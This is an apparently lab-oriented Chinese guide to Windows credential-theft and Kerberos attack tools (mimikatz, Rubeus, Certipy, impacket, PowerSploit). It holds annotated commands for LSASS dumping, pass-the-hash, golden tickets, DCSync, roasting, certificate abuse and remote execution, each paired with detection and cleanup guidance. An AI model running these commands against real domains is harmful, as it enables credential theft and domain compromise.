# Windows 凭据获取与域内 Kerberos 工具

本文整理本目录内 mimikatz、Rubeus、Certipy、impacket、PowerSploit 与 BloodHound 的原文入口，把关键命令和源码片段拆到独立代码围栏中逐行注释，并补充输入前提、目标环境、预期行为、检测线索与清理步骤。

材料分三类，阅读时注意区分：

- **上游原文**：本目录下各仓库的原始文件，按固定提交原样保存，未改动；文中引用时给出文件与行号或章节。
- **上游片段（原样）**：直接摘录到代码围栏中的上游命令或代码行，围栏内没有本库注释。
- **本库注释版 / 本库整理示例**：为讲解而补写的注释行、占位符替换或按上游参数说明拼写的命令，围栏内带 `#`（或 `//`）注释；不是上游原文，也没有在本库执行过。

所有命令中的 `<DOMAIN>`、`<USER>`、`<PASSWORD>`、`<NTLM_HASH>`、`<KRBTGT_NTLM_HASH>`、`<DOMAIN_SID>`、`<DC_IP>`、`<TARGET>` 等均为占位符，需替换为自有实验域中的值；不要填入真实生产凭据。上游 README 内的哈希、口令、域名和票据为作者实验样例或截断文本，不具备可用性。

相关库内资料：[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)、[Windows 审计证据](../../../检测响应/Windows审计证据/README.md)、[Sigma 规则](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则](../../../检测响应/YARA文件规则/README.md)、[ActiveDirectory 目录](../../../身份权限/ActiveDirectory目录/README.md)。

---

## 1. mimikatz：从 LSASS 读取凭据与票据

**适用环境与前提**：Windows x86/x64，源文件位于 `mimikatz/`。上游 `README.md` 第 94–119 行的 Building 段说明项目是 Visual Studio 解决方案，需 VS 2010/2012/2013 构建（可选驱动需 WinDDK 7.1），并给出 GitHub Releases 的二进制位置。读取进程内存中的凭据通常需要管理员权限（或 SYSTEM）并启用 `SeDebugPrivilege`；受保护进程（PPL）、Credential Guard 等主机保护会限制可读取范围，属本库补写的前提说明。

### 上游原文：快速用法

摘自 `mimikatz/README.md` 第 44–92 行（原样，未改）：

```text
log
privilege::debug
```

```text
sekurlsa::logonpasswords
sekurlsa::tickets /export

sekurlsa::pth /user:Administrateur /domain:winxp /ntlm:f193d757b4d487ab7e5a3743f038f713 /run:cmd
```

```text
kerberos::golden /admin:administrateur /domain:chocolate.local /sid:S-1-5-21-130452501-2365100805-3685010670 /krbtgt:310b643c5316c8c3c70a10cfb17e2e31 /ticket:chocolate.kirbi
```

```text
lsadump::dcsync /user:domain\krbtgt /domain:lab.local
```

### 本库注释版：最小读取流程

以下为按上游模块名与语法补写的注释版，第三行起为占位符，未执行：

```text
log                                                     # 开启日志：把后续输出同时写入当前目录的 mimikatz.log，便于对照；结束前检查并删除该文件
privilege::debug                                        # 请求 SeDebugPrivilege（调试特权，LUID 20）；成功时回显 Privilege '20' OK，失败则后续无法打开受保护进程
sekurlsa::logonpasswords                                # 调用 sekurlsa 模块枚举登录会话，读取 LSASS 内存中的认证包数据（msv、tspkg、wdigest、kerberos、dpapi、ssp 等）
sekurlsa::tickets /export                               # 把当前会话的 Kerberos 票据导出为 .kirbi 文件到当前目录；每个文件可被后续 kerberos::ptt 使用
exit                                                    # 退出交互；mimikatz.log 与导出的 .kirbi 不会自动删除，需要手动清理
```

逐项含义与前提：

- `log`：README 第 46 行把 `log` 与 `privilege::debug` 列为最简起步；日志会写到运行目录。
- `privilege::debug`：对应 `mimikatz/modules/kuhl_m_privilege.c`，打开当前进程令牌的调试特权。
- `sekurlsa::logonpasswords`：核心实现在 `mimikatz/modules/sekurlsa/`；README 第 19–37 行给出作者实验机的输出样例。明文是否出现取决于目标系统版本与内存中残留的认证包（例如新系统默认不再缓存 WDigest 明文），不能把上游样例行当作所有主机的预期输出。
- `sekurlsa::pth`：用密码哈希创建网络登录会话并启动 `/run:` 指定的进程（需要凭据、域、用户名）；`/export` 与 `kerberos::golden` 属票据伪造与导出用法，详见 README 第 58–92 行。

### 检测线索

- 进程访问：`lsass.exe` 被打开并读取内存（Sysmon Event ID 10 ProcessAccess，`GrantedAccess` 含读取/查询权限，来源进程名异常）。参见 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)。
- 文件痕迹：运行目录新增 `mimikatz.log`、`*.kirbi`、`*.dmp` 等文件；导出票据时尤为明显。
- 规则：本目录 `mimikatz/kiwi_passwords.yar` 含 6 条 YARA 规则，可直接作为文件/内存扫描线索（原文自带头注释，未改）：
  - `mimikatz`：按 x86/x64 可执行代码字节序列匹配工具本体；
  - `mimikatz_lsass_mdmp`：`uint32(0) == 0x504d444d`（MDMP 头）且含 `System32\lsass.exe` 宽字符，用于识别 LSASS 内存转储；
  - `mimikatz_kirbi_ticket`：匹配 ASN.1 票据起始结构；
  - `wce`、`lsadump`、`power_pe_injection`：分别针对 WCE、SAM/LSA 导出行为与反射 PE 注入的痕迹。
  规则的误报取决于样本背景，只用于提供候选，需结合主机上下文判断。相关用法见 [YARA 文件规则](../../../检测响应/YARA文件规则/README.md) 与 [用 YARA 找出同时可写可执行的 PE 节](../../../检测响应/YARA文件规则/用 YARA 找出同时可写可执行的 PE 节.md)。
- 日志关联：读取 LSASS 常与随后的 4624（登录类型 3/9）或 4768/4769 票据使用相邻出现；参见 [Windows 审计证据](../../../检测响应/Windows审计证据/README.md) 与 [关联同一账户先失败后成功的登录事件](../../../检测响应/Sigma规则/关联同一账户先失败后成功的登录事件.md)。

### 清理与恢复

1. `exit` 退出 mimikatz；删除运行目录中的 `mimikatz.log`、导出的 `*.kirbi` 及任何转储文件。
2. 若使用 `sekurlsa::pth` 启动了新进程，结束该进程；其新登录会话随进程结束而释放。
3. 若导出过票据或出于演练需要，实验域可回滚虚拟机快照；真实事件中票据与口令视同泄露，按事件响应流程轮换（`krbtgt` 两次重置、受影响账户改密），参见 [事件响应](../../../检测响应/事件响应/README.md)。

原文入口：[mimikatz/README.md](mimikatz/README.md)（第 16–37 行示例输出、第 44–92 行快速用法、第 94–127 行构建与许可）；规则：[mimikatz/kiwi_passwords.yar](mimikatz/kiwi_passwords.yar)；模块源码：[kuhl_m_privilege.c](mimikatz/mimikatz/modules/kuhl_m_privilege.c)、[kuhl_m_sekurlsa.c](mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c)。

---

## 2. Rubeus：Kerberos 票据请求、Roasting 与票据应用

**适用环境与前提**：C# 工具，README 第 4134 行起为编译说明（面向其他 .NET 版本的提示见第 4140 行）。需要在有域账户上下文的 Windows 主机上运行；Kerberos 请求依赖可达的 KDC（TCP/UDP 88）与域时钟偏差范围；LDAP 枚举依赖域控制器查询。`/ptt` 写入当前登录会话，`/luid` 写入其他会话需要管理员权限（README 第 2077 行）。

### 上游原文：README 中的参数说明摘录

`Rubeus/README.md` 第 3084–3125 行（kerberoast）要点：`/spn:X`、`/user:X`、`/ou:X` 缩小范围；`/stats` 统计；`/outfile:FILE` 输出哈希；`/simple` 直接打印；`/nowrap` 不折行；`/ticket:X` 复用已有 TGT 以免 LDAP 查询；`/tgtdeleg` 使用 tgtdeleg 技巧获取 TGT；`/aes` 请求 AES 票据；`/rc4opsec` 只枚举并在验证可行时攻击未启用 AES 的账户；`/delay:MILLISECONDS` 与 `/jitter:1-100` 控制请求间隔；`/nopreauth:USER` 改为发送 AS-REQ。

`Rubeus/README.md` 第 3392–3463 行（asreproast）要点：若域用户未启用 Kerberos 预认证，可请求 AS-REP 后离线破解；`/format:X` 默认 John the Ripper，`/format:hashcat` 对应 hashcat mode 18200；`/outfile:FILE` 写文件。

### 本库整理示例：Kerberoasting 与 AS-REP Roasting

以下命令按上述参数说明拼写并补注释，占位符需替换，未执行：

```text
Rubeus.exe kerberoast /outfile:<OUTFILE> /nowrap /delay:<MS> /jitter:<PCT>
```

```text
kerberoast                     # 动作名：对域内（或由 /user、/spn、/ou 限定的）带 SPN 的账户请求 TGS；默认按账户支持的最高加密类型请求
/outfile:<OUTFILE>             # 把请求到的票据哈希逐行写到该文件（通常为 $krb5tgs$... 格式），文件是后续离线破解的输入，也是清理对象
/nowrap                        # 关闭控制台折行，便于复制；仅影响显示
/delay:<MS>                    # 每个 TGS-REQ 之间暂停的毫秒数；避免瞬间产生大量 4769 事件
/jitter:<PCT>                  # 与 /delay 搭配的随机抖动百分比（1–100），降低请求节律的规律性
```

```text
Rubeus.exe asreproast /format:hashcat /outfile:<OUTFILE>
```

```text
asreproast                     # 枚举未要求 Kerberos 预认证的账户并发送不带预认证的 AS-REQ（无需任何口令即可触发）
/format:hashcat                # 输出格式选择 hashcat（mode 18200）；默认值为 john
/outfile:<OUTFILE>             # 哈希保存路径；输出形如 $krb5asrep$<user>@<DOMAIN>:...
```

### 本库整理示例：请求 TGT、应用票据与清理

```text
Rubeus.exe asktgt /user:<USER> /rc4:<NTLM_HASH> /domain:<DOMAIN> /dc:<DC_HOST> /ptt /opsec
```

```text
asktgt                         # 动作名：用口令或哈希向 KDC 请求 TGT
/user:<USER>                   # 目标账户名（sAMAccountName）
/rc4:<NTLM_HASH>               # 以账户 NT 哈希（RC4-HMAC 密钥）作为预认证凭据；也可改用 /aes256:<KEY>、/password:<PASSWORD> 等参数
/domain:<DOMAIN>               # 账户所在域 FQDN
/dc:<DC_HOST>                  # 指定域控制器主机名；省略时按系统默认解析
/ptt                           # 请求成功后直接把 TGT 提交到当前登录会话，无需先写 .kirbi 再 ptt
/opsec                         # 采用上游文档所述的规避性请求选项（以 README 第 312–371 行 Opsec Notes 为准），不保证不被检测
```

```text
Rubeus.exe ptt /ticket:<TICKET_FILE_OR_BASE64>
```

```text
ptt                            # 动作名：将已有票据注入当前（或以 /luid:0x... 指定的）登录会话；调用 LsaCallAuthenticationPackage 提交 KERB_SUBMIT_TKT_REQUEST
/ticket:<TICKET_FILE_OR_BASE64># 可为 .kirbi 文件路径或该文件的 Base64 文本；票据内容来自自有实验环境
```

```text
Rubeus.exe purge               # 清空当前登录会话的 Kerberos 票据缓存，用于演练结束后移除 ptt 注入的票据
```

**预期行为**：`kerberoast` 与 `asreproast` 会先在控制台打印枚举到的账户信息，再输出哈希或用 `/outfile` 落盘；`asktgt` 成功后显示 TGT 信息或直接应用；`ptt` 打印 `Ticket successfully imported!`（README 第 2092 行）。README 中的 `testlab.local`、`dfm.a` 等均为作者实验域示例。

### 检测线索

- 4769（Kerberos 服务票据请求）：短时间内同一来源账户对多个 SPN 请求 TGS，尤其加密类型为 RC4（0x17）时可作为候选；`/delay` 与 `/jitter` 只改变节奏，不消除事件。
- 4768（TGT 请求）：`asreproast` 触发不带预认证的 AS-REQ（账户设置了“不要求 Kerberos 预认证”），即使未成功认证也会出现在域控日志中。
- 进程命令行：Sysmon Event ID 1 或 4688 中 `Rubeus.exe` 及 `kerberoast`/`asreproast`/`ptt`/`asktgt` 等参数名是直接线索。
- 文件与内存：`Rubeus.yar` 通过 .NET TypeLibGUID `658C8B7F-3664-4A95-9572-A3E5871DFC06` 匹配公开构建的 Rubeus PE，可用于文件落地扫描；改名或重编译会改变该特征。

检测规则资料：[Sigma 规则](../../../检测响应/Sigma规则/README.md)、[Sigma 规则、修饰符与关联规范](../../来源说明/Sigma 规则、修饰符与关联规范.md)、[为 4688 PowerShell 筛选规则写清 Sigma 字段前提](../../../检测响应/Sigma规则/为 4688 PowerShell 筛选规则写清 Sigma 字段前提.md)。缓解思路（本库补写）：对服务账户使用 25 位以上随机口令或组托管服务账户（gMSA），禁用可选的 RC4 加密类型，监控并清理不必要的 SPN；审计“不要求预认证”的账户设置。

### 清理与恢复

1. `Rubeus.exe purge` 或 `klist purge` 清除注入票据；结束由 `/createnetonly` 或 `/ptt` 启动的进程。
2. 删除 `/outfile` 生成的哈希文件与 `asktgt /outfile` 保存的 `.kirbi` 文件。
3. 实验域回滚快照；若演练涉及伪造票据或导出真实哈希，按真实事件处理：重置 `krbtgt` 两次并轮换受影响凭据。

原文入口：[Rubeus/README.md](Rubeus/README.md)（第 76–120 行命令行总览、第 2075–2160 行 ptt、第 3084–3143 行 kerberoast 与 opsec 表、第 3392–3463 行 asreproast）；规则：[Rubeus/Rubeus.yar](Rubeus/Rubeus.yar)；示例命令源码：[Kerberoast.cs](Rubeus/Rubeus/Commands/Kerberoast.cs)、[Asreproast.cs](Rubeus/Rubeus/Commands/Asreproast.cs)、[Ptt.cs](Rubeus/Rubeus/Commands/Ptt.cs)、[Roast.cs](Rubeus/Rubeus/lib/Roast.cs)。

---

## 3. Certipy：AD CS 枚举、证书请求与证书认证

**适用环境与前提**：Python 工具；`README.md` 徽标显示要求 Python 3.12+，安装与逐步用法在上游 Wiki（未归档，链接见第 28、34、40 行）。`README.md` 第 7 行声明支持识别的 AD CS 攻击路径为 ESC1–ESC17，并提醒仅在授权环境使用。目标为启用 Active Directory Certificate Services 的域；命令参数以本目录保存的解析器源码为准（`certipy/commands/parsers/find.py`、`req.py`、`auth.py`、`target.py`）。

### 本库整理示例：枚举、请求与认证

以下命令按解析器源码中的参数名拼写，未执行：

```bash
certipy find -u <USER>@<DOMAIN> -p <PASSWORD> -dc-ip <DC_IP> -stdout -vulnerable
```

```bash
certipy                      # 入口程序，子命令由 certipy/commands/parsers/ 注册
find                         # 子命令：枚举 AD CS（证书模板、CA、企业 CA 配置、Web 注册端点）并分析可被利用的配置
-u <USER>@<DOMAIN>           # 域账户（target.py：-u/-username，格式 username@domain）
-p <PASSWORD>                # 口令；也可改用 -hashes [lmhash:]nthash、-k（Kerberos/ccache）或 -aes <hex key>
-dc-ip <DC_IP>               # 域控制器 IP；省略时从目标 FQDN 解析（target.py 说明）
-stdout                      # 把结果直接以文本输出到控制台；另有 -text、-json、-csv、-output <prefix>
-vulnerable                  # 只显示经嵌套组成员关系判断为可利用的证书模板；另有 -enabled、-dc-only、-oids、-hide-admins
```

```bash
certipy req -u <USER>@<DOMAIN> -p <PASSWORD> -ca <CA_NAME> -template <TEMPLATE> -upn <TARGET_UPN> -dc-ip <DC_IP>
```

```bash
req                          # 子命令：向 AD CS 提交证书请求（默认走 RPC；-web 改用 Web Enrollment，-dcom 改用 DCOM）
-ca <CA_NAME>                # 企业 CA 的通用名称，RPC/DCOM 方式必填（req.py 第 57–62 行）
-template <TEMPLATE>         # 证书模板名，默认 User（req.py 第 66–72 行）
-upn <TARGET_UPN>            # 在证书 Subject Alternative Name 中写入替代 UPN；仅当模板允许申请人提供主体信息时才会被接受
-dc-ip <DC_IP>               # 域控制器 IP；LDAP 连接默认使用 ldaps（target.py 第 144–151 行）
```

```bash
certipy auth -pfx <FILE.pfx> -dc-ip <DC_IP>
```

```bash
auth                         # 子命令：用 PFX/P12 证书向域认证（PKINIT），获取 Kerberos TGT，并可进一步请求 NT 哈希
-pfx <FILE.pfx>              # 证书与私钥文件（auth.py 解析器要求必填）；如设置了口令再用 -password 提供
-dc-ip <DC_IP>               # 域控制器 IP
```

### 上游片段：模板与注册标志常量

`certipy/lib/constants.py` 将模板属性按 IntFlag 分类。下面摘录与“申请人可自定主体/SAN”及“无需域认证即可注册”直接相关的定义（第 292–328 行与第 176–216 行，代码原样，`...` 表示省略了相邻的其它定义）：

```python
class CertificateNameFlag(IntFlag):
    NONE = 0x00000000  # No special naming behavior
    ENROLLEE_SUPPLIES_SUBJECT = 0x00000001  # Enrollee can specify subject name
    ...
    ENROLLEE_SUPPLIES_SUBJECT_ALT_NAME = (
        0x00010000  # Enrollee can specify subject alternative names
    )
```

```python
class EnrollmentFlag(IntFlag):
    NONE = 0x00000000  # No special enrollment behavior
    ...
    CT_FLAG_DOMAIN_AUTHENTICATION_NOT_REQUIRED = (
        0x00000080  # Domain authentication not required for enrollment
    )
```

读取这些常量的意义（本库补写）：`find` 的判定逻辑会检查模板的 `msPKI-Certificate-Name-Flag` 是否包含 `ENROLLEE_SUPPLIES_SUBJECT`（0x1）或 `ENROLLEE_SUPPLIES_SUBJECT_ALT_NAME`（0x10000），以及注册是否需要域认证（0x80）等标志，再结合模板 ACL 判断谁能注册。具体 ESC 编号与利用条件以上游 Wiki 和原实现为准，本库不复制攻击步骤正文。

### 检测线索

- CA 与模板侧：CA 日志中的证书申请/颁发事件（如 4886、4887）与模板或 CA 配置变更（4899、4900）；`certipy find` 本身也会产生 LDAP 查询（读取 `pKIEnrollmentService`、证书模板对象、`nTSecurityDescriptor`），可与正常管理行为基线比对。
- 请求异常：同一账户在短时间内为与自身不匹配的 UPN/DNS 名申请证书；证书模板 `Client Authentication` 用途被非预期账户大量使用。
- HTTP 指纹：`constants.py` 第 22–24 行定义 `LATEST_EDGE_VERSION = "136.0.3240.50"` 并拼出 Edge 的 `USER_AGENT`，Web Enrollment 请求会使用该 UA；它不是可靠的唯一特征，但可与 IIS 日志中的证书注册路径联合筛选。
- 缓解（本库补写，供对照）：关闭模板的“在申请中提供使用者”与“提供 SAN”标志，对敏感模板启用管理者审批，按厂商指引启用强证书映射并清理过宽模板 ACL。

### 清理与恢复

1. 删除本地生成的 `*.pfx`、`*.ccache`、`<prefix>.txt/json` 报告文件。
2. 实验 CA 中吊销或删除演练期间颁发的证书，回滚被修改的模板 ACL/标志（如曾改动）；恢复域控与 CA 快照。
3. 真实事件中吊销证书、检查是否被用于 PKINIT 登录，并按事件响应流程轮换相关账户密钥。

原文入口：[Certipy/README.md](Certipy/README.md)；常量：[certipy/lib/constants.py](Certipy/certipy/lib/constants.py)；参数解析：[parsers/find.py](Certipy/certipy/commands/parsers/find.py)、[parsers/req.py](Certipy/certipy/commands/parsers/req.py)、[parsers/auth.py](Certipy/certipy/commands/parsers/auth.py)、[parsers/target.py](Certipy/certipy/commands/parsers/target.py)；认证实现：[commands/auth.py](Certipy/certipy/commands/auth.py)。库内域身份资料见 [ActiveDirectory 目录](../../../身份权限/ActiveDirectory目录/README.md) 与 [限定 OU 清点实验域托管服务账户](../../../身份权限/ActiveDirectory目录/限定 OU 清点实验域托管服务账户.md)。

---

## 4. impacket：远程哈希导出、票据与远程执行示例

**适用环境与前提**：Python 库与示例脚本；`README.md` 第 53–66 行列出 `Impacket v0.13.1` 与开发版 `v0.14.0-dev`，支持 Python 3.10–3.15，推荐 `pipx install impacket`。示例位于 `impacket/examples/`，多数以 `域/用户:口令@目标` 的位置参数给出凭据，或用 `-hashes`、`-k`、`-aesKey` 认证；`-dc-ip` 指定域控。以下命令按各脚本 `add_argument` 定义拼写，未执行。

### 本库整理示例：Roasting（只读查询）

```bash
GetUserSPNs.py -request -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
```

```bash
GetUserSPNs.py                # 示例脚本：通过 LDAP 枚举带 SPN 的用户账户，并可代其请求 TGS 做 Kerberoasting（文件头第 12–24 行说明）
-request                      # 请求 TGS 并按 John/hashcat 可读格式输出（默认关闭；-outputfile 会自动启用 -request）
-dc-ip <DC_IP>                # 域控制器 IP
'<DOMAIN>/<USER>:<PASSWORD>'  # 用于 LDAP 查询的域凭据；也可用 -hashes 提供哈希或 -k 使用 ccache
```

```bash
GetNPUsers.py -dc-ip <DC_IP> -request -format hashcat -outputfile <OUTFILE> '<DOMAIN>/'
```

```bash
GetNPUsers.py                # 示例脚本：列出不需预认证的账户并请求 AS-REP（Kerberos 预认证缺失检测）
-dc-ip <DC_IP>               # 域控制器 IP
-request                     # 请求 TGT 并以可破解格式输出 AS-REP 哈希
-format hashcat              # 输出格式：hashcat 或 john（默认 hashcat）
-outputfile <OUTFILE>        # 写入文件；该文件是清理对象
'<DOMAIN>/'                  # 只给域名时不带凭据，匿名向域控查询可预认证的账户列表
```

### 本库整理示例：DCSync、远程执行与票据

```bash
secretsdump.py -just-dc-ntlm -outputfile <OUTFILE> -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>'
```

```bash
secretsdump.py                # 示例脚本：从远端提取 SAM/LSA 机密或通过目录复制接口导出域哈希；文件头第 12–31 行说明其会按需启动服务并在结束后恢复
-just-dc-ntlm                # 只导出 NTDS.DIT 中的 NTLM 哈希（走 DRSUAPI/DRSGetNCChanges，不导出 Kerberos 密钥）；-just-dc 则包含密钥
-outputfile <OUTFILE>         # 输出基名，脚本会追加 .ntds、.sam、.secrets 等后缀
-dc-ip <DC_IP>                # 域控制器 IP
'<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>'  # 需要具备目录复制权限的域账号；可换为 -hashes 或 -k
```

```bash
psexec.py '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
wmiexec.py '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
atexec.py '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>' '<COMMAND>'
```

```bash
psexec.py                     # 通过 SMB 上传并创建服务执行命令（基于 RemComSvc，文件头第 12–19 行）；需要目标管理员权限与 SMB 可达
wmiexec.py                    # 通过 WMI 执行命令并回传输出；-com-version、-share 可调细节，适合对比服务创建类告警
atexec.py                     # 通过任务计划程序（Task Scheduler）执行命令；与 psexec 的服务创建痕迹不同，属于另一类检测面
```

```bash
getTGT.py -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
ticketer.py -nthash <KRBTGT_NTLM_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> <FORGED_USER>
dacledit.py -action read -target-dn '<TARGET_DN>' -principal '<PRINCIPAL>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
```

```bash
getTGT.py                     # 用口令/哈希/AES 密钥向 KDC 请求 TGT，并保存为 ccache 文件供 -k 认证使用
-dc-ip <DC_IP>                # 域控制器 IP
ticketer.py                   # 伪造票据（Golden/Silver 等）；下面三个参数为脚本必填项
-nthash <KRBTGT_NTLM_HASH>    # 用于签发票据的密钥哈希（实验域自建 krbtgt 的哈希）；-aesKey 可改用 AES 密钥
-domain-sid <DOMAIN_SID>      # 目标域 SID
-domain <DOMAIN>              # 目标域 FQDN
dacledit.py                   # 读取或修改目录对象 DACL；-action 可选 read/write/remove/backup/restore
-action read                  # 只读查看目标对象 ACE，不改动目录（作为对照先读后改）
-target-dn '<TARGET_DN>'      # 目标对象的 distinguishedName；也可改用 -target <sAMAccountName>
-principal '<PRINCIPAL>'      # 关注的主体（sAMAccountName）；-rights 可选 FullControl、ResetPassword、WriteMembers、DCSync、Custom
```

**预期行为**：`GetUserSPNs.py -request` 输出 `$krb5tgs$23$...` 哈希；`GetNPUsers.py` 输出 `$krb5asrep$23$...`；`secretsdump.py` 写 `*.ntds`/`*.secrets` 等文件并在控制台打印记录；`psexec.py` 启动临时服务并给出交互 shell；`wmiexec.py` 以半交互方式回显命令输出；`atexec.py` 不提供交互 shell，只回显单次命令结果；`dacledit.py -action read` 只打印 ACE。以上行为来自脚本文件头与参数定义，本库未运行验证。

### 检测线索

- Roasting：4769（RC4 加密的 TGS 批量请求）与 4768（无预认证 AS-REQ），见 [Sigma 规则](../../../检测响应/Sigma规则/README.md)。
- DCSync：目录服务访问事件（4662）中出现复制权限 GUID（如 `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` 与 `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`，可在 `Certipy/certipy/lib/constants.py` 的 `EXTENDED_RIGHTS_MAP` 中对照名称），且来源主机并非常规域控。
- 远程执行：`psexec.py` 会在目标上创建并随后删除服务（System 7045 服务安装、服务体系列名与临时二进制），参见 [为 System 7045 写服务路径候选规则](../../../检测响应/Sigma规则/为 System 7045 写服务路径候选规则.md) 与 [Windows 服务管理](../../../Windows/服务管理/README.md)；`atexec.py` 留下任务创建与 `taskeng`/`svchost` 派生进程；`wmiexec.py` 常见 `WmiPrvSE.exe` 派生子进程。参见 [Windows 日志分析](../../../检测响应/Windows日志分析/README.md) 与 [Win32 CIM：服务与进程属性](../../来源说明/Win32 CIM：服务与进程属性.md)。

### 清理与恢复

1. 删除 `GetNPUsers`/`GetUserSPNs`/`secretsdump` 生成的输出文件、`getTGT.py` 生成的 ccache 与 `ticketer.py` 生成的票据文件。
2. 目标侧确认无残留服务、临时二进制与计划任务（`sc query`、`schtasks /query` 对照基线）。
3. 实验域回滚；真实事件按凭据泄露处置：重置 `krbtgt` 两次、轮换被导出的账户口令与 Kerberos 密钥、审查域控复制权限。

原文入口：[impacket/README.md](impacket/README.md)、[impacket/LICENSE](impacket/LICENSE)；示例源码：[GetUserSPNs.py](impacket/examples/GetUserSPNs.py)、[GetNPUsers.py](impacket/examples/GetNPUsers.py)、[secretsdump.py](impacket/examples/secretsdump.py)、[psexec.py](impacket/examples/psexec.py)、[wmiexec.py](impacket/examples/wmiexec.py)、[atexec.py](impacket/examples/atexec.py)、[getTGT.py](impacket/examples/getTGT.py)、[ticketer.py](impacket/examples/ticketer.py)、[dacledit.py](impacket/examples/dacledit.py)、[rbcd.py](impacket/examples/rbcd.py)、[dpapi.py](impacket/examples/dpapi.py)。

---

## 5. PowerSploit：GPP 口令、凭据注入与进程转储

**适用环境与前提**：Windows PowerShell 模块；上游 `README.md` 第 1 行声明 “This project is no longer supported”，第 190–192 行写明全部脚本为 BSD 3-Clause。下列脚本位于 `PowerSploit/Exfiltration/`，有的需要域内读取权限（GPP），有的需要管理员权限（打开其他进程内存）。

### 上游说明摘录（`PowerSploit/README.md` 第 85–87、101–107、133–135 行）

上游将 `Invoke-CredentialInjection`（第 85–87 行）描述为：在不触发可疑的 4648（显式凭据登录）事件的情况下用明文凭据创建登录——脚本以 SYSTEM 启动挂起的 `winlogon.exe` 或复用已有 `WinLogon` 进程，向其注入 DLL 并在其中调用 `LsaLogonUser`，再模拟新登录令牌；`Get-GPPPassword`（第 101–103 行）被描述为读取通过组策略首选项推送的账户明文口令与其他信息；`Get-GPPAutologon`（第 105–107 行）从 `registry.xml` 读取自动登录口令；`Out-Minidump`（第 133–135 行）生成进程的完整内存 minidump。

### 本库整理示例：读取 SYSVOL 中的 GPP 口令

```powershell
Import-Module .\Exfiltration\Exfiltration.psd1                      # 按上游 README 的模块方式加载（模块清单与脚本同目录）；也可以按脚本注释中的帮助直接调用函数
Get-GPPPassword -Verbose                                            # 函数无必填参数：在域环境中枚举 SYSVOL 策略目录内的 cpassword 字段并解密显示；仅执行读取
Get-GPPPassword -Server <DC_HOST>                                   # 可选 -Server：指定向哪台域控查询；另有 -SearchForest 开关按脚本注释说明扩展搜索范围
```

- 输入前提：已加入域的 Windows 主机，域用户可以读取 `\\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\` 下的策略文件（真实域中通常默认允许）。脚本帮助列出的查找对象包括 `groups.xml`、`scheduledtasks.xml`、`services.xml`、`datasources.xml`。
- 预期行为：上游函数在找到含 `cpassword` 的 XML 时输出账户名与解密后的口令；找不到时无输出。上游脚本内已知的 GPP AES 密钥为公开常量，解密不需要额外密钥。
- 检测线索：SYSVOL 策略文件的批量读取（5145 详细文件共享审计，或 Sysmon 文件访问/网络共享访问）；后续若使用所得口令登录，则出现对应的 4624/4768。参见 [只读查看实验 OU 的对象权限与委派范围](../../../身份权限/ActiveDirectory目录/只读查看实验 OU 的对象权限与委派范围.md) 与 [Windows 审计证据](../../../检测响应/Windows审计证据/README.md)。
- 清理与修复：该函数只读，不在本机留写入痕迹；演练后在域策略中移除 `cpassword`（微软已通过 MS14-025 停止通过 GPP 分发口令），并轮换曾暴露的账户口令。

### 本库整理示例：进程内存转储与凭据注入（仅说明调用形态）

```powershell
Out-Minidump -Process (Get-Process -Id <PID>) -DumpFilePath <DMP_PATH>   # 对指定进程调用 MiniDumpWriteDump 写内存转储；-Process 接收进程对象（上游示例为 Get-Process -Id 4293），-DumpFilePath 指定输出；默认目标常被用于 LSASS，需要管理员权限
Remove-Item <DMP_PATH>                                                   # 转储文件包含进程内存中的敏感数据，演练结束后立即删除
```

```powershell
Invoke-CredentialInjection -DomainName <DOMAIN> -UserName <USER> -Password <PASSWORD> -NewWinLogon   # 上游示例形态：启动新的 winlogon.exe 并以给定明文凭据创建登录、注入 DLL；参数名见脚本 Param 块
Invoke-CredentialInjection -DomainName <DOMAIN> -UserName <USER> -Password <PASSWORD> -ExistingWinLogon -LogonType NetworkCleartext   # 复用已有 winlogon.exe 的变体；-LogonType 与 -AuthPackage（如 Msv1_0）也可指定
```

上述参数名来自三个脚本的 `Param(...)` 块与 `.EXAMPLE` 段（`Process`、`DumpFilePath`；`DomainName`、`UserName`、`Password`、`NewWinLogon`、`ExistingWinLogon`、`LogonType`、`AuthPackage`），路径与凭据已替换为占位符，未运行验证。`Invoke-CredentialInjection.ps1` 文件较大（约 454 KB，含内嵌 C# 代码），`Invoke-Mimikatz.ps1` 未归档，位置见上游仓库说明。转储文件可被 `mimikatz/kiwi_passwords.yar` 的 `mimikatz_lsass_mdmp` 规则命中（判据为 MDMP 文件头 + `System32\lsass.exe` 字符串）；检测上还应关注对 `lsass.exe` 的进程访问（Sysmon Event ID 10）与新增 `.dmp` 文件。

原文入口：[PowerSploit/README.md](PowerSploit/README.md)、[Get-GPPPassword.ps1](PowerSploit/Exfiltration/Get-GPPPassword.ps1)、[Out-Minidump.ps1](PowerSploit/Exfiltration/Out-Minidump.ps1)、[Invoke-CredentialInjection.ps1](PowerSploit/Exfiltration/Invoke-CredentialInjection.ps1)、[VolumeShadowCopyTools.ps1](PowerSploit/Exfiltration/VolumeShadowCopyTools.ps1)、[Exfiltration/Usage.md](PowerSploit/Exfiltration/Usage.md)。

---

## 6. BloodHound：把身份暴露面映射成可读路径

**适用环境与前提**：`BloodHound/README.md` 第 1–18 行说明该仓库是 BloodHound Legacy（v4），2023 年后不再维护并已弃用，后继为 `SpecterOps/BloodHound` Community Edition；原文档仍可通过 `docs/README.md`、`docs/index.rst` 与上游只读文档站访问。仓库 `Collectors/` 下为 SharpHound 采集器（`.exe`/`.ps1`）与 `AzureHound.md`；本库只归档说明文档，不包含采集器二进制或脚本。

